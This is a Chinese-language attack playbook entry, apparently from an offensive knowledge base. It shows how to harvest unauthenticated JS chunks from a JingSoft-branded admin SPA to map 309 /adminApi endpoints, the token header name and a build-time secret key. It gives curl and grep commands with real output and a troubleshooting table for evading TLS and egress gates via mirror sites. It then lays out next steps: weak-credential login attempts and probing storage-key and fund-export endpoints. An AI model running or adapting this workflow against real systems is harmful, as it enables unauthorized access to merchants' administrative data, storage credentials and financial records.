# 运营后台 SPA 静态分片零鉴权：离线还原 309 条 /adminApi 契约 + 构建期密钥

## 0. 适用指纹与前置

- 目标后台为 vue-admin-plus / umi 系构建的 SPA，静态产物落在 **`/package/admin/static/js/`**（壳页 `/package/admin/`）
- 前端把鉴权头名、路由表、全部接口封装都编译进 `app.js` 与异步分片
- 零账号 / 零 Cookie / 零 Token；全部只读 GET + 本地离线解析
- `--noproxy '*'` 直连；某些域名（如本组里的主站）受出口 / TLS 指纹闸门，`curl` 直接报 `TLS unexpected eof` 或 0 字节 —— 换**同构建的镜像站点**取同一路径即可，不要据此判定"静态面不可读"

## 1. 复现

### 1.1 取件

```bash
H=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 壳页 → 现取主包名（hash 随构建变化）
curl -sS --noproxy '*' -A "$UA" "$H/package/admin/" -o idx.html -w '%{http_code} %{size_download}\n'
grep -oE '/package/admin/static/js/[A-Za-z0-9_.-]+\.js' idx.html | sort -u
```

实测：

```
GET /package/admin/static/js/vab-chunk-406ec44c.e3f0d922.js → 200 / 76591B  application/javascript
GET /package/admin/static/js/vab-chunk-16e6bfe5.0061ad33.js → 200 / 244786B
GET /package/admin/static/js/vab-chunk-bc050c32.bc0d30db.js → 200 / 179859B
GET /package/admin/static/js/574.d4b0433f.js                → 200 / 436397B
GET /package/admin/static/js/770.d8cbee26.js                → 200 / 383754B
```

主包：`app.js` = 223920B，md5 `3dd5236b1fcc08e475ee0ca8af16c77e`（与另一部署逐字节相同 ⇒ 同一份构建）。

### 1.2 离线提取（零发包）

```bash
cat app.js chunk_* | grep -oE '/adminApi/[A-Za-z0-9_/-.]+' | sort -u | tee adminapi.txt
wc -l adminapi.txt                      # 309 条唯一端点（324 处调用）
grep -o '/merchantApi/[A-Za-z0-9_/-.]*' app.js | sort -u | wc -l    # 0
grep -oE 'tokenName:"[^"]*"|tokenTableName:"[^"]*"' app.js
grep -oiE 'VUE_APP_SECRET_KEY[^,;]{0,320}' app.js
```

原文样例（逐字来自 app.js）：

```js
function n(e){return t.A.get("/adminApi/manage.Order/list",{params:e})}
function u(e){return t.A.get("/adminApi/manage.Order/detail",{params:e})}
function r(){return n.A.get("/adminApi/Storage/list")}
function s(e){return n.A.post("/adminApi/Storage/setup",e)}
function i(e){return n.A.get("/adminApi/Storage/detail",{params:e})}
function l(){return(0,s.A)({url:"/adminApi/router/getList",method:"get"})}
```

配置项：

```
tokenName:"admin-token", tokenTableName:"admin-token", storage:"localStorage"
VUE_APP_SECRET_KEY:"<REDACTED 296 字符 base64>"
VUE_APP_RANDOM:"2026-10-25 19:53:56-<buildtag>"
lastBuildTime:"2026-10-25 19:53:56"
品牌：鲸商城 / JingSoft；repository: admin-plus
```

## 2. 判据

1. `/package/admin/static/js/*.js` 匿名 GET 返回 200 + `application/javascript`；
2. 合并全部 chunk 后 `/adminApi/*` 唯一路径数十至数百条（本次 309 / 324 次调用），且 `/merchantApi/*` 为 0（说明确实是后台应用前缀）；
3. `app.js` 内明文 `tokenName:"admin-token"`（后续打动态面的鉴权头名）与 `VUE_APP_SECRET_KEY`（长 base64）；
4. 至少命中一类**高价值读写面**：对象存储密钥读写 `Storage/list|setup|detail`、资金导出 `manage.Cash/exportAlipayExcelUrl`、订单 `manage.Order/list|detail`、后端下发路由 `router/getList`。

## 3. 阴性结果（别夸大）

`/adminApi/Backup*`、`/adminApi/Database*`、`mysqlexport`、`.sql`、`dbfile` 字面量**全部 0 命中**——本构建没有备份/拖库接口。等价能力只有 `Storage/*`（对象存储密钥读写）与 `manage.Cash/export*ExcelUrl`（资金流水导出）。

## 4. 失败常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 静态路径 404 | 前缀不对。扫 `static/js/`、`assets/`、`package/<其他 app>/static/js/`；从壳页 HTML 的 `<script src>` 反推 |
| `.js` 返回 0 字节 / TLS unexpected eof | 该站被出口 / TLS 指纹闸门。换同构建镜像站，或 Django/Python 裸 ssl（不设 ALPN）+ 代理出口 |
| 分片 200 但内容是挂起页 | 站点已被托管接管，动态面与静态面都不在本机，换站 |
| grep 不到 `/adminApi` | 该后台用相对路径或别的前缀，改搜 `/api`、`Api/`、`request({url:` |
| `VUE_APP_SECRET_KEY` 为空 | 该构建未注入；别据此判定"无密钥"，继续搜 `secret|signKey|appId|accessKey` |

## 5. 影响与用法

- 零凭据获得**后台完整暴露面清单**（309 条端点 + 头名 + 路由机制）+ 一枚构建期 `VUE_APP_SECRET_KEY`，把后续"盲猜后台接口"变成"照单点菜"；
- 若该 secret 被用于签名/加密参数，还可能直接构造合法请求（**本次未验证其消费点，不做此断言**）；
- 下一步：对 `/adminApi/auth/login` 做受控弱凭据验证（≤50 次/入口）、对 `manage.Order/list`、`Storage/list` 等只读端点探真实鉴权边界（401/200 三态），并核对 secret 是否参与签名。

## 6. 与其它条目的关系

- kb#27798：同类手法（运营后台 SPA chunk 零鉴权）但目标是 `admin.<平台域>` 的 umi 主包 + 136 个 chunk，判据是 `/api/admin/*` + `X-Admin-Token`。本条是 `/package/admin/` 前缀 + `/adminApi/*` + `admin-token`，框架与产品不同，互不覆盖。